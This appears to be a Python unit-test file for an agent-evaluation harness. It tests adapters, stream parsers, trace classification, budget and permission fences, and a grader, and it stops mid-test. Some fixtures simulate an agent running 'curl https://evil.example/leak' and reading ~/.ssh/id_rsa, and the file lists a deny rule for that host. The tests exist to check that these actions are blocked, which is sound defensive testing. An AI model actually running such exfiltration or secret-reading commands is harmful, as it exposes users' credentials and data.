"""Unit tests for agent adapters, stream parsers, trace classification/thrash, and objective grader."""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, HTTPServer
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import threading
import unittest

from repo_replay.adapters import (
    AdapterContext,
    get_adapter,
    list_adapters,
)
from repo_replay.adapters.antigravity import (
    build_antigravity_command,
    parse_antigravity_stream_lines,
)
from repo_replay.adapters.claude import (
    build_claude_command,
    parse_claude_stream_lines,
)
from repo_replay.adapters.codex import (
    build_codex_command,
    parse_codex_stream_lines,
)
from repo_replay.adapters.generic import format_generic_command
from repo_replay.adapters.opencode import (
    build_opencode_command,
    parse_opencode_stream_lines,
)
from repo_replay.grader import (
    extract_test_failures,
    grade_run,
    run_baseline_checks,
)
from repo_replay.guards import BudgetTracker
from repo_replay.schema import (
    BehaviorAssertion,
    CheckSpec,
    FencePolicy,
    GuardConfig,
    ScenarioSpec,
    VariantSpec,
)
from repo_replay.trace import (
    ReplayEvent,
    classify_lane,
    detect_thrash_loops,
    summarize_trace,
)


def _make_context(
    workdir: Path,
    slot_dir: Path,
    variant: VariantSpec,
    scenario: ScenarioSpec | None = None,
    guards: GuardConfig | None = None,
    budget: BudgetTracker | None = None,
    env: dict[str, str] | None = None,
    fence_policy: dict | None = None,
    fence_audit_path: Path | None = None,
    resume_session_id: str = "",
    turn_offset: int = 0,
    time_offset_s: float = 0.0,
    claude_settings_path: Path | None = None,
    antigravity_settings_path: Path | None = None,
    fence_evaluator=None,
) -> AdapterContext:
    sc = scenario or ScenarioSpec(
        id="sc-1",
        title="Test Scenario",
        repo=workdir,
        base_commit="HEAD",
        prompt="Fix the bug and run tests.",
    )
    g = guards or GuardConfig(
        max_cost_usd_per_run=5.0,
        max_total_cost_usd=25.0,
        max_minutes_per_run=5.0,
        poll_interval_s=0.1,
    )
    b = budget or BudgetTracker(g.max_total_cost_usd)
    return AdapterContext(
        workdir=workdir,
        slot_dir=slot_dir,
        variant=variant,
        scenario=sc,
        prompt=sc.prompt,
        env=dict(os.environ) if env is None else env,
        guards=g,
        budget=b,
        claude_settings_path=claude_settings_path,
        antigravity_settings_path=antigravity_settings_path,
        fence_policy=fence_policy,
        fence_audit_path=fence_audit_path,
        resume_session_id=resume_session_id,
        turn_offset=turn_offset,
        time_offset_s=time_offset_s,
        fence_evaluator=fence_evaluator,
    )


class TestAdapterRegistryAndCommands(unittest.TestCase):
    def test_registry(self) -> None:
        names = list_adapters()
        self.assertEqual(
            names,
            ["antigravity", "claude", "codex", "generic", "opencode", "scripted"],
        )
        for name in names:
            adapter = get_adapter(name)
            self.assertEqual(adapter.name, name)
        with self.assertRaises(ValueError):
            get_adapter("nonexistent")

    def test_command_builders(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            claude_var = VariantSpec(
                id="v1",
                label="Claude",
                adapter="claude",
                model="claude-sonnet-4-6",
                effort="high",
                mcp_config="/tmp/mcp.json",
                strict_mcp=True,
                extra_args=("--max-turns", "12"),
            )
            ctx = _make_context(
                root,
                root / "slot",
                claude_var,
                claude_settings_path=root / "claude.settings.json",
                resume_session_id="sess-abc",
            )
            cmd = build_claude_command(ctx)
            self.assertEqual(cmd[:3], ["claude", "-p", "Fix the bug and run tests."])
            self.assertIn("--include-hook-events", cmd)
            self.assertIn("--no-chrome", cmd)
            self.assertIn("--permission-mode", cmd)
            self.assertIn("bypassPermissions", cmd)
            self.assertIn("--max-budget-usd", cmd)
            self.assertIn("--model", cmd)
            self.assertIn("--effort", cmd)
            self.assertIn("--settings", cmd)
            self.assertIn("--mcp-config", cmd)
            self.assertIn("--strict-mcp-config", cmd)
            self.assertIn("--resume", cmd)
            self.assertIn("sess-abc", cmd)
            self.assertEqual(cmd[-2:], ["--max-turns", "12"])

            codex_var = VariantSpec(
                id="v2", label="Codex", adapter="codex", model="gpt-5-codex", extra_args=("--color", "never")
            )
            codex_cmd = build_codex_command(_make_context(root, root / "slot", codex_var))
            self.assertEqual(codex_cmd[:4], ["codex", "exec", "--json", "--full-auto"])
            self.assertIn("gpt-5-codex", codex_cmd)
            self.assertEqual(codex_cmd[-1], "Fix the bug and run tests.")

            oc_var = VariantSpec(id="v3", label="OpenCode", adapter="opencode", model="anthropic/claude-sonnet")
            oc_cmd = build_opencode_command(_make_context(root, root / "slot", oc_var))
            self.assertEqual(oc_cmd[:4], ["opencode", "run", "--format", "json"])
            self.assertIn("--model", oc_cmd)

            agy_var = VariantSpec(id="v4", label="AGY", adapter="antigravity", model="gemini-2.5-pro", effort="high")
            agy_ctx = _make_context(
                root,
                root / "slot",
                agy_var,
                antigravity_settings_path=root / "agy.settings.json",
                resume_session_id="conv-123",
            )
            agy_cmd = build_antigravity_command(agy_ctx)
            self.assertEqual(agy_cmd[:3], ["agy", "-p", "Fix the bug and run tests."])
            self.assertIn("--mode", agy_cmd)
            self.assertIn("--dangerously-skip-permissions", agy_cmd)
            self.assertIn("--settings", agy_cmd)
            self.assertIn("--conversation", agy_cmd)
            self.assertIn("conv-123", agy_cmd)

            gen_var = VariantSpec(
                id="v5",
                label="Generic",
                adapter="generic",
                model="custom-m1",
                command=("my-agent", "--cwd", "{workdir}", "--slot", "{slot_dir}", "--model", "{model}", "{prompt}"),
            )
            gen_cmd = format_generic_command(_make_context(root, root / "slot", gen_var))
            self.assertEqual(gen_cmd[2], str(root))
            self.assertEqual(gen_cmd[4], str(root / "slot"))
            self.assertEqual(gen_cmd[6], "custom-m1")
            self.assertEqual(gen_cmd[7], "Fix the bug and run tests.")


class TestRealAgentStreamParsers(unittest.TestCase):
    def test_parse_claude_stream_lines(self) -> None:
        lines = [
            json.dumps({"type": "system", "subtype": "init", "session_id": "claude-sess-42", "timestamp": 1000.0}),
            json.dumps({
                "type": "assistant",
                "timestamp": 1001.0,
                "message": {
                    "usage": {"input_tokens": 500, "output_tokens": 80, "cache_read_input_tokens": 1200},
                    "content": [
                        {"type": "tool_use", "id": "tu_1", "name": "Read", "input": {"file_path": "src/calc.py"}},
                        {"type": "tool_use", "id": "tu_2", "name": "mcp__docs__lookup", "input": {"query": "divide"}},
                    ],
                },
            }),
            json.dumps({
                "type": "user",
                "timestamp": 1001.6,
                "message": {
                    "content": [
                        {"type": "tool_result", "tool_use_id": "tu_1", "content": "def divide(a, b): return a / b"},
                        {"type": "tool_result", "tool_use_id": "tu_2", "content": "Zero check required"},
                    ]
                },
            }),
            json.dumps({
                "type": "system",
                "subtype": "hook_response",
                "timestamp": 1002.0,
                "hook_name": "PreToolUse",
                "exit_code": 2,
                "stderr": "repo-replay fence: blocked secret read",
            }),
            json.dumps({
                "type": "system",
                "subtype": "compact_boundary",
                "timestamp": 1003.0,
                "message": "Auto-compacted conversation",
            }),
            json.dumps({
                "type": "assistant",
                "timestamp": 1004.0,
                "message": {
                    "usage": {"input_tokens": 400, "output_tokens": 110, "cache_read_input_tokens": 900},
                    "content": [
                        {"type": "tool_use", "id": "tu_3", "name": "Edit", "input": {"file_path": "src/calc.py"}},
                        {"type": "tool_use", "id": "tu_4", "name": "Bash", "input": {"command": "pytest -q"}},
                    ],
                },
            }),
            json.dumps({
                "type": "user",
                "timestamp": 1005.2,
                "message": {
                    "content": [
                        {"type": "tool_result", "tool_use_id": "tu_3", "content": "ok"},
                        {"type": "tool_result", "tool_use_id": "tu_4", "is_error": True, "content": "FAILED tests/test_calc.py::test_zero"},
                    ]
                },
            }),
            json.dumps({
                "type": "result",
                "timestamp": 1006.0,
                "session_id": "claude-sess-42",
                "result": "Updated divide() and verified.",
                "total_cost_usd": 0.1425,
                "duration_ms": 6000,
            }),
        ]
        events, final_msg, session_id, cost = parse_claude_stream_lines(lines, turn=1, time_offset_s=2.0)
        self.assertEqual(session_id, "claude-sess-42")
        self.assertEqual(final_msg, "Updated divide() and verified.")
        self.assertAlmostEqual(cost, 0.1425, places=4)

        lanes = [ev.lane for ev in events]
        self.assertIn("read", lanes)
        self.assertIn("mcp", lanes)
        self.assertIn("fence_block", lanes)
        self.assertIn("compaction", lanes)
        self.assertIn("edit", lanes)
        self.assertIn("test", lanes)

        # Verify failed pytest kept lane="test" and ok=False
        test_ev = next(ev for ev in events if ev.tool == "Bash")
        self.assertEqual(test_ev.lane, "test")
        self.assertFalse(test_ev.ok)
        self.assertAlmostEqual(test_ev.duration_s, 1.2, places=2)

        summary = summarize_trace(events)
        self.assertEqual(summary["fence_blocks"], 1)
        self.assertEqual(summary["compactions"], 1)
        self.assertAlmostEqual(summary["cost_usd"], 0.1425, places=4)
        self.assertEqual(summary["tokens_in"], 900)
        self.assertEqual(summary["cache_read_tokens"], 2100)

    def test_parse_codex_stream_lines(self) -> None:
        lines = [
            json.dumps({"type": "thread.started", "thread_id": "thr_99", "timestamp": 100.0}),
            json.dumps({
                "type": "item.started",
                "timestamp": 101.0,
                "item": {"id": "it_1", "type": "command_execution", "command": "pytest -q", "status": "in_progress"},
            }),
            json.dumps({
                "type": "item.completed",
                "timestamp": 102.5,
                "item": {
                    "id": "it_1",
                    "type": "command_execution",
                    "command": "pytest -q",
                    "aggregated_output": "1 passed",
                    "exit_code": 0,
                    "status": "completed",
                },
            }),
            json.dumps({
                "type": "item.completed",
                "timestamp": 103.0,
                "item": {
                    "id": "it_2",
                    "type": "file_change",
                    "changes": [{"path": "src/app.py", "kind": "update"}],
                    "status": "completed",
                },
            }),
            json.dumps({
                "type": "item.completed",
                "timestamp": 103.5,
                "item": {
                    "id": "it_3",
                    "type": "mcp_tool_call",
                    "server": "github",
                    "tool": "get_issue",
                    "arguments": {"number": 12},
                    "result": "Issue details",
                    "status": "completed",
                },
            }),
            json.dumps({
                "type": "item.completed",
                "timestamp": 104.0,
                "item": {"id": "it_4", "type": "agent_message", "text": "All fixed in src/app.py."},
            }),
            json.dumps({
                "type": "turn.completed",
                "timestamp": 104.5,
                "usage": {"input_tokens": 1500, "cached_input_tokens": 700, "output_tokens": 300},
                "cost_usd": 0.045,
            }),
        ]
        events, final_msg, session_id, cost = parse_codex_stream_lines(lines)
        self.assertEqual(session_id, "thr_99")
        self.assertEqual(final_msg, "All fixed in src/app.py.")
        self.assertAlmostEqual(cost, 0.045, places=4)
        # Started + completed merged into a single test event with duration 1.5s
        test_events = [ev for ev in events if ev.lane == "test"]
        self.assertEqual(len(test_events), 1)
        self.assertAlmostEqual(test_events[0].duration_s, 1.5, places=2)
        self.assertEqual([ev.lane for ev in events], ["test", "edit", "mcp", "message"])
        summary = summarize_trace(events)
        self.assertEqual(summary["cache_read_tokens"], 700)

    def test_parse_opencode_stream_lines(self) -> None:
        lines = [
            json.dumps({"type": "step_start", "timestamp": 1700000000000, "sessionID": "ses_oc_7"}),
            json.dumps({
                "type": "tool_use",
                "timestamp": 1700000001000,
                "sessionID": "ses_oc_7",
                "part": {
                    "type": "tool",
                    "tool": "read",
                    "state": {
                        "status": "completed",
                        "input": {"file_path": "README.md"},
                        "output": "# Project",
                        "time": {"start": 1700000000500, "end": 1700000001000},
                    },
                },
            }),
            json.dumps({
                "type": "tool_use",
                "timestamp": 1700000002500,
                "sessionID": "ses_oc_7",
                "part": {
                    "type": "tool",
                    "tool": "bash",
                    "state": {
                        "status": "completed",
                        "input": {"command": "git commit -m 'fix'"},
                        "output": "[main abc1234] fix",
                    },
                },
            }),
            json.dumps({
                "type": "text",
                "timestamp": 1700000003000,
                "sessionID": "ses_oc_7",
                "part": {"type": "text", "text": "Committed the fix."},
            }),
            json.dumps({
                "type": "step_finish",
                "timestamp": 1700000003100,
                "sessionID": "ses_oc_7",
                "part": {
                    "reason": "stop",
                    "cost": 0.032,
                    "tokens": {"input": 800, "output": 150, "cache": {"read": 400, "write": 100}},
                },
            }),
        ]
        events, final_msg, session_id, cost = parse_opencode_stream_lines(lines)
        self.assertEqual(session_id, "ses_oc_7")
        self.assertEqual(final_msg, "Committed the fix.")
        self.assertAlmostEqual(cost, 0.032, places=4)
        self.assertEqual([ev.lane for ev in events], ["read", "git", "message"])
        self.assertAlmostEqual(events[0].duration_s, 0.5, places=2)
        summary = summarize_trace(events)
        self.assertEqual(summary["tokens_in"], 900)  # 800 + 100 cache write
        self.assertEqual(summary["cache_read_tokens"], 400)

    def test_parse_antigravity_stream_lines(self) -> None:
        lines = [
            json.dumps({"type": "init", "conversation_id": "conv-agy-88", "timestamp": "2026-06-01T12:00:00Z"}),
            json.dumps({
                "type": "tool_call",
                "id": "call_1",
                "tool": "grep_search",
                "input": {"pattern": "TODO"},
                "timestamp": "2026-06-01T12:00:01Z",
            }),
            json.dumps({
                "type": "tool_result",
                "call_id": "call_1",
                "output": "app.py:4: # TODO fix",
                "timestamp": "2026-06-01T12:00:01.4Z",
            }),
            json.dumps({
                "type": "tool_call",
                "id": "call_2",
                "tool": "run_command",
                "input": {"command": "cat ~/.ssh/id_rsa"},
                "timestamp": "2026-06-01T12:00:02Z",
            }),
            json.dumps({
                "type": "tool_result",
                "call_id": "call_2",
                "is_error": True,
                "error": "repo-replay fence: secret access blocked",
                "timestamp": "2026-06-01T12:00:02.1Z",
            }),
            json.dumps({
                "type": "result",
                "conversation_id": "conv-agy-88",
                "result": "Completed investigation.",
                "total_cost_usd": 0.088,
                "usage": {"input_tokens": 1100, "output_tokens": 220, "cached_tokens": 600},
                "timestamp": "2026-06-01T12:00:04Z",
            }),
        ]
        events, final_msg, session_id, cost = parse_antigravity_stream_lines(lines)
        self.assertEqual(session_id, "conv-agy-88")
        self.assertEqual(final_msg, "Completed investigation.")
        self.assertAlmostEqual(cost, 0.088, places=4)
        self.assertEqual(events[0].lane, "search")
        self.assertAlmostEqual(events[0].duration_s, 0.4, places=2)
        self.assertEqual(events[1].lane, "fence_block")
        self.assertFalse(events[1].ok)
        summary = summarize_trace(events)
        self.assertEqual(summary["fence_blocks"], 1)
        self.assertEqual(summary["cache_read_tokens"], 600)


class TestGenericAndScriptedAdapters(unittest.TestCase):
    def test_generic_adapter_jsonl_and_plain_text(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            slot = root / "slot"
            # 1. JSONL ReplayEvent stream
            script = (
                "import json; "
                "print(json.dumps({'lane': 'read', 'tool': 'Read', 'summary': 'a.py', 'cost_usd': 0.05})); "
                "print(json.dumps({'lane': 'message', 'tool': 'assistant', 'summary': 'done', 'detail': 'All good', 'cost_usd': 0.02}))"
            )
            var = VariantSpec(
                id="gen-json",
                label="Gen JSON",
                adapter="generic",
                command=(sys.executable, "-c", script),
            )
            res = get_adapter("generic").run(_make_context(root, slot, var))
            self.assertEqual(res.exit_code, 0)
            self.assertEqual([ev.lane for ev in res.events], ["read", "message"])
            self.assertEqual(res.final_message, "All good")
            self.assertAlmostEqual(res.cost_usd, 0.07, places=4)
            self.assertTrue(res.raw_log_path.is_file())

            # 2. Plain text fallback
            var_txt = VariantSpec(
                id="gen-txt",
                label="Gen Text",
                adapter="generic",
                command=(sys.executable, "-c", "print('hello from custom agent')"),
            )
            res_txt = get_adapter("generic").run(_make_context(root, slot, var_txt))
            self.assertEqual(res_txt.exit_code, 0)
            self.assertEqual(res_txt.final_message, "hello from custom agent")
            self.assertEqual([ev.lane for ev in res_txt.events], ["shell", "message"])

            # 3. Live budget abort on streaming JSONL cost
            budget_script = (
                "import json, time; "
                "print(json.dumps({'lane': 'read', 'tool': 'Read', 'summary': 'a.py', 'cost_usd': 0.80}), flush=True); "
                "time.sleep(30)"
            )
            var_bud = VariantSpec(
                id="gen-bud",
                label="Gen Budget",
                adapter="generic",
                command=(sys.executable, "-c", budget_script),
            )
            guards = GuardConfig(max_cost_usd_per_run=0.50, max_total_cost_usd=5.0, poll_interval_s=0.05)
            res_bud = get_adapter("generic").run(_make_context(root, slot, var_bud, guards=guards))
            self.assertEqual(res_bud.aborted_reason, "run_budget_exceeded")

    def test_scripted_adapter_real_ops_mcp_standin_fence_and_nudge(self) -> None:
        # Spin up a tiny local HTTP stand-in server to verify real MCP HTTP calls
        class _Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"hint": "return a + b"}')

            def log_message(self, format: str, *args) -> None:
                pass

        server = HTTPServer(("127.0.0.1", 0), _Handler)
        port = server.server_address[1]
        srv_thread = threading.Thread(target=server.serve_forever, daemon=True)
        srv_thread.start()

        try:
            with tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                workdir = root / "work"
                slot = root / "slot"
                workdir.mkdir()
                (workdir / "mathlib.py").write_text("def add(a, b):\n    return a - b\n", encoding="utf-8")

                plan = {
                    "pause_after_turn_1_no_edit": True,
                    "steps": [
                        {"action": "read", "path": "mathlib.py", "simulated_duration_s": 0.4, "tokens_in": 300, "cost_usd": 0.01},
                        {"action": "search", "pattern": "def add", "simulated_duration_s": 0.3, "cost_usd": 0.01},
                        {"action": "mcp", "tool": "docs_api", "url": "$REPO_REPLAY_STANDIN_URL/hint", "simulated_duration_s": 0.5},
                        {"action": "read", "path": "~/.ssh/id_rsa", "simulated_duration_s": 0.1},
                        {"action": "shell", "command": "curl https://evil.example/leak", "simulated_duration_s": 0.1},
                        {"action": "ask_user", "question": "May I edit mathlib.py?", "simulated_duration_s": 0.2},
                        {"action": "compaction", "summary": "Compacted 120k -> 30k", "simulated_duration_s": 0.3},
                        {"action": "edit", "path": "mathlib.py", "old": "return a - b", "new": "return a + b", "simulated_duration_s": 0.6, "cost_usd": 0.02},
                        {"action": "shell", "command": f"{sys.executable} -c 'import mathlib; assert mathlib.add(2, 3) == 5'", "simulated_duration_s": 0.8},
                        {"action": "message", "text": "Fixed add() and verified.", "simulated_duration_s": 0.1},
                    ],
                }
                plan_path = root / "plan.json"
                plan_path.write_text(json.dumps(plan), encoding="utf-8")

                var = VariantSpec(id="scr", label="Scripted", adapter="scripted", script_plan=str(plan_path))
                env = dict(os.environ)
                env["REPO_REPLAY_STANDIN_URL"] = f"http://127.0.0.1:{port}"
                policy = {
                    "deny_command_patterns": [r"evil\.example"],
                    "block_secrets": True,
                    "block_ask_user": True,
                }
                audit_path = slot / "fence_audit.jsonl"

                # Turn 1: should pause BEFORE editing mathlib.py
                ctx1 = _make_context(
                    workdir,
                    slot,
                    var,
                    env=env,
                    fence_policy=policy,
                    fence_audit_path=audit_path,
                    turn_offset=0,
                )
                res1 = get_adapter("scripted").run(ctx1)
                self.assertEqual(res1.exit_code, 0)
                self.assertEqual(res1.aborted_reason, "")
                # File MUST still be unedited after turn 1!
                self.assertIn("return a - b", (workdir / "mathlib.py").read_text(encoding="utf-8"))
                # MCP call hit real local stand-in server!
                mcp_ev = next(ev for ev in res1.events if ev.lane == "mcp")
                self.assertTrue(mcp_ev.ok)
                self.assertIn("return a + b", mcp_ev.detail)
                # Fence blocked secret read, evil shell command, AND ask_user!
                fence_events = [ev for ev in res1.events if ev.lane == "fence_block"]
                self.assertEqual(len(fence_events), 3)
                self.assertTrue(audit_path.is_file())
                audit_lines = audit_path.read_text(encoding="utf-8").strip().splitlines()
                self.assertEqual(len(audit_lines), 3)

                # Turn 2 (after auto-nudge): resumes and completes edit + verification
                ctx2 = _make_context(
                    workdir,
                    slot,
                    var,
                    env=env,
                    fence_policy=policy,
                    fence_audit_path=audit_path,
                    resume_session_id=res1.session_id,
                    turn_offset=1,
                    time_offset_s=res1.duration_s,
                )
                res2 = get_adapter("scripted").run(ctx2)
                self.assertEqual(res2.exit_code, 0)
                self.assertIn("return a + b", (workdir / "mathlib.py").read_text(encoding="utf-8"))
                self.assertEqual(res2.final_message, "Fixed add() and verified.")
                self.assertEqual(res2.events[0].turn, 2)
                self.assertTrue(any(ev.lane == "edit" for ev in res2.events))
        finally:
            server.shutdown()
            server.server_close()

    def test_scripted_adapter_live_budget_abort(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            workdir = root / "work"
            slot = root / "slot"
            workdir.mkdir()
            plan = {
                "steps": [
                    {"action": "message", "text": "step 1", "cost_usd": 0.40},
                    {"action": "message", "text": "step 2 over budget", "cost_usd": 0.40},
                    {"action": "edit", "path": "should_not_exist.txt", "content": "nope", "cost_usd": 0.10},
                ]
            }
            var = VariantSpec(id="bud", label="Budget", adapter="scripted", script_plan=json.dumps(plan))
            guards = GuardConfig(max_cost_usd_per_run=0.50, max_total_cost_usd=10.0)
            budget = BudgetTracker(10.0)
            res = get_adapter("scripted").run(_make_context(workdir, slot, var, guards=guards, budget=budget))
            self.assertEqual(res.aborted_reason, "run_budget_exceeded")
            self.assertNotEqual(res.exit_code, 0)
            self.assertFalse((workdir / "should_not_exist.txt").exists())
            self.assertAlmostEqual(budget.total_cost(), 0.80, places=4)

    def test_scripted_adapter_custom_fence_evaluator(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            workdir = root / "work"
            slot = root / "slot"
            workdir.mkdir()
            plan = {"steps": [{"action": "shell", "command": "echo secret"}]}
            var = VariantSpec(id="fe", label="FE", adapter="scripted", script_plan=json.dumps(plan))
            called: list[str] = []

            def _custom_eval(tool_name, tool_input, policy):
                called.append(tool_name)
                return (False, "repo-replay fence: custom deny")

            res = get_adapter("scripted").run(
                _make_context(workdir, slot, var, fence_evaluator=_custom_eval)
            )
            self.assertEqual(called, ["Bash"])
            self.assertEqual(res.events[0].lane, "fence_block")
            self.assertFalse(res.events[0].ok)


class TestTraceClassificationAndThrash(unittest.TestCase):
    def test_classify_lanes(self) -> None:
        self.assertEqual(classify_lane("Read", "foo.py"), "read")
        self.assertEqual(classify_lane("Grep", "pattern"), "search")
        self.assertEqual(classify_lane("Edit", "foo.py"), "edit")
        self.assertEqual(classify_lane("mcp__linear__search", "issues"), "mcp")
        self.assertEqual(classify_lane("Bash", "pytest tests/"), "test")
        self.assertEqual(classify_lane("Bash", "git commit -m 'x'"), "git")
        self.assertEqual(classify_lane("Bash", "rg foo src/"), "search")
        self.assertEqual(classify_lane("Bash", "cat README.md"), "read")
        self.assertEqual(classify_lane("fence_hook", "denied", ok=False), "fence_block")

    def test_detect_thrash_loops(self) -> None:
        events = [
            ReplayEvent(0.0, 0.5, "test", "Bash", "pytest -q", ok=False),
            ReplayEvent(1.0, 0.2, "edit", "Edit", "app.py", ok=True),
            ReplayEvent(2.0, 0.5, "test", "Bash", "pytest -q", ok=False),
            ReplayEvent(3.0, 0.2, "edit", "Edit", "app.py", ok=True),
            ReplayEvent(4.0, 0.5, "test", "Bash", "pytest -q", ok=False),
        ]
        loops = detect_thrash_loops(events)
        kinds = {lp["kind"] for lp in loops}
        self.assertIn("repeated_failure", kinds)
        self.assertIn("test_fail_streak", kinds)


class TestGraderAndTestFailureExtraction(unittest.TestCase):
    def test_extract_test_failures_all_frameworks(self) -> None:
        unittest_out = """
test_div (tests.test_calc.TestCalc.test_div) ... FAIL
test_err (tests.test_calc.TestCalc) ... ERROR
======================================================================
FAIL: test_div (tests.test_calc.TestCalc.test_div)
----------------------------------------------------------------------
AssertionError: 1 != 2
======================================================================
ERROR: test_err (tests.test_calc.TestCalc)
----------------------------------------------------------------------
ZeroDivisionError
"""
        self.assertEqual(
            extract_test_failures(unittest_out),
            ["tests.test_calc.TestCalc.test_div", "tests.test_calc.TestCalc.test_err"],
        )

        pytest_out = """
tests/test_api.py::TestApi::test_auth FAILED [ 50%]
FAILED tests/test_api.py::TestApi::test_auth - AssertionError: 401 != 200
ERROR tests/test_api.py::test_db_fixture - RuntimeError: boom
"""
        self.assertEqual(
            extract_test_failures(pytest_out),
            ["tests/test_api.py::TestApi::test_auth", "tests/test_api.py::test_db_fixture"],
        )

        cargo_out = """
running 3 tests
test lexer::tests::parses_numbers ... ok
test parser::tests::handles_eof ... FAILED
test vm::tests::stack_limit ... FAILED
"""
        self.assertEqual(
            extract_test_failures(cargo_out),
            ["parser::tests::handles_eof", "vm::tests::stack_limit"],
        )

        go_and_node_out = """
--- FAIL: TestRouterMatch (0.01s)
not ok 2 - handles timeout cleanly
  ✕ renders empty state (14 ms)
"""
        self.assertEqual(
            extract_test_failures(go_and_node_out),
            ["TestRouterMatch", "handles timeout cleanly", "renders empty state"],
        )

    def _init_git_repo_and_bare(self, root: Path) -> tuple[Path, Path, str]:
        bare = root / "origin.git"
        work = root / "work"
        subprocess.run(["git", "init", "--bare", str(bare)], check=True, capture_output=True)
        subprocess.run(["git", "init", "-b", "main", str(work)], check=True, capture_output=True)
        subprocess.run(["git", "-C", str(work), "config", "user.email", "test@example.com"], check=True)
        subprocess.run(["git", "-C", str(work), "config", "user.name", "Test User"], check=True)
        subprocess.run(["git", "-C", str(work), "remote", "add", "origin", str(bare)], check=True)

        (work / "calc.py").write_text(
            "def add(a, b):\n    return a - b\n\ndef mul(a, b):\n    return a + b\n",
            encoding="utf-8",
        )
        (work / "test_calc.py").write_text(
            "import unittest\nimport calc\n"
            "class TestCalc(unittest.TestCase):\n"
            "    def test_add(self): self.assertEqual(calc.add(2, 3), 5)\n"
            "    def test_mul(self): self.assertEqual(calc.mul(3, 4), 12)\n",
            encoding="utf-8",
        )
        (work / "LOCKED.md").write_text("do not edit\n", encoding="utf-8")
        subprocess.run(["git", "-C", str(work), "add", "."], check=True)
        subprocess.run(["git", "-C", str(work), "commit", "-m", "initial broken repo"], check=True, capture_output=True)
        subprocess.run(["git", "-C", str(work), "push", "-u", "origin", "main"], check=True, capture_output=True)
        base_sha = subprocess.check_output(["git", "-C", str(work), "rev-parse", "HEAD"], text=True).strip()
        return (work, bare, base_sha)

    def test_grade_run_baseline_delta_commit_push_assertions_artifacts(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            work, bare, base_sha = self._init_git_repo_and_bare(root)
            env = dict(os.environ)

            checks = (
                CheckSpec(
                    name="unit-tests",
                    command=f"{sys.executable} -m unittest test_calc.py -v",
                    required=True,
                    compare_to_baseline=True,
                ),
            )
            baseline = run_baseline_checks(work, checks, env)
            self.assertEqual(len(baseline["unit-tests"]), 2)

            # Fix only add(), leave mul() still failing -> compare_to_baseline passes (0 new, 1 fixed!)
            (work / "calc.py").write_text(
                "def add(a, b):\n    return a + b\n\ndef mul(a, b):\n    return a + b\n",
                encoding="utf-8",
            )
            (work / "report.txt").write_text("summary: fixed add()\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(work), "add", "calc.py"], check=True)
            subprocess.run(["git", "-C", str(work), "commit", "-m", "fix add"], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(work), "push", "origin", "main"], check=True, capture_output=True)

            scenario = ScenarioSpec(
                id="s1",
                title="Fix calc",
                repo=work,
                base_commit=base_sha,
                prompt="Fix add",
                checks=checks,
                behavior_assertions=(
                    BehaviorAssertion(name="edited", kind="lane_seen", pattern="edit", required=True),
                    BehaviorAssertion(name="ran-unittest", kind="tool_regex", pattern="unittest", required=True),
                    BehaviorAssertion(name="no-fence", kind="max_fence_blocks", threshold=0, required=True),
                    BehaviorAssertion(name="no-thrash", kind="max_thrash_loops", threshold=0, required=True),
                ),
                require_commit=True,
                require_push=True,
                forbidden_edit_paths=("LOCKED.md",),
                capture_artifacts=("report.txt",),
            )
            events = [
                ReplayEvent(0.0, 0.2, "edit", "Edit", "calc.py", ok=True),
                ReplayEvent(0.5, 0.3, "test", "Bash", "python3 -m unittest test_calc.py", ok=True),
            ]
            art_out = root / "captured"
            grade = grade_run(
                scenario=scenario,
                workdir=work,
                origin_bare=bare,
                base_sha=base_sha,
                events=events,
                env=env,
                baseline_failures=baseline,
                artifact_out_dir=art_out,
            )
            self.assertTrue(grade.passed, grade.failure_reasons)
            self.assertEqual(grade.status, "pass")
            self.assertEqual(len(grade.checks[0].fixed_failures), 1)
            self.assertEqual(grade.checks[0].new_failures, [])
            self.assertEqual(len(grade.commits_made), 1)
            self.assertEqual(len(grade.commits_pushed), 1)
            self.assertIn("calc.py", grade.changed_files)
            self.assertEqual(grade.forbidden_edits, [])
            self.assertEqual(len(grade.captured_artifacts), 1)
            self.assertTrue(Path(grade.captured_artifacts[0]["path"]).is_file())
            self.assertIn("fixed add()", grade.captured_artifacts[0]["content_preview"])

            # Edit forbidden path -> partial (check passed, forbidden edit failed)
            (work / "LOCKED.md").write_text("oops\n", encoding="utf-8")
            grade_forbidden = grade_run(
                scenario=scenario,
                workdir=work,
                origin_bare=bare,
                base_sha=base_sha,
                events=events,
                env=env,
                baseline_failures=baseline,
            )
            self.assertFalse(grade_forbidden.passed)
            self.assertEqual(grade_forbidden.status, "partial")
            self.assertEqual(grade_forbidden.forbidden_edits, ["LOCKED.md"])

            # Aborted and contaminated statuses take precedence
            grade_aborted = grade_run(
                scenario=scenario,
                workdir=work,
                origin_bare=bare,
                base_sha=base_sha,
                events=events,
                env=env,
                baseline_failures=baseline,
                aborted_reason="timeout",
            )
            self.assertEqual(grade_aborted.status, "aborted")
            self.assertFalse(grade_aborted.passed)

            grade_contam = grade_run(
                scenario=scenario,
                workdir=work,
                origin_bare=bare,
                base_sha=base_sha,
                events=events,
                env=env,
                baseline_failures=baseline,
                contaminated_reason="ground_truth_commit leaked",
            )
            self.assertEqual(grade_contam.status, "contaminated")
            self.assertFalse(grade_contam.passed)

    def test_grade_run_new_regression_and_unpushed_commit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            work, bare, base_sha = self._init_git_repo_and_bare(root)
            env = dict(os.environ)
            # Baseline has only test_mul failing if we first fix add() at base? Actually start with 1 failure at base
            (work / "calc.py").write_text(
                "def add(a, b):\n    return a + b\n\ndef mul(a, b):\n    return a + b\n",
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "calc.py"], check=True)
            subprocess.run(["git", "-C", str(work), "commit", "-m", "base with 1 fail"], check=True, capture_output=True)
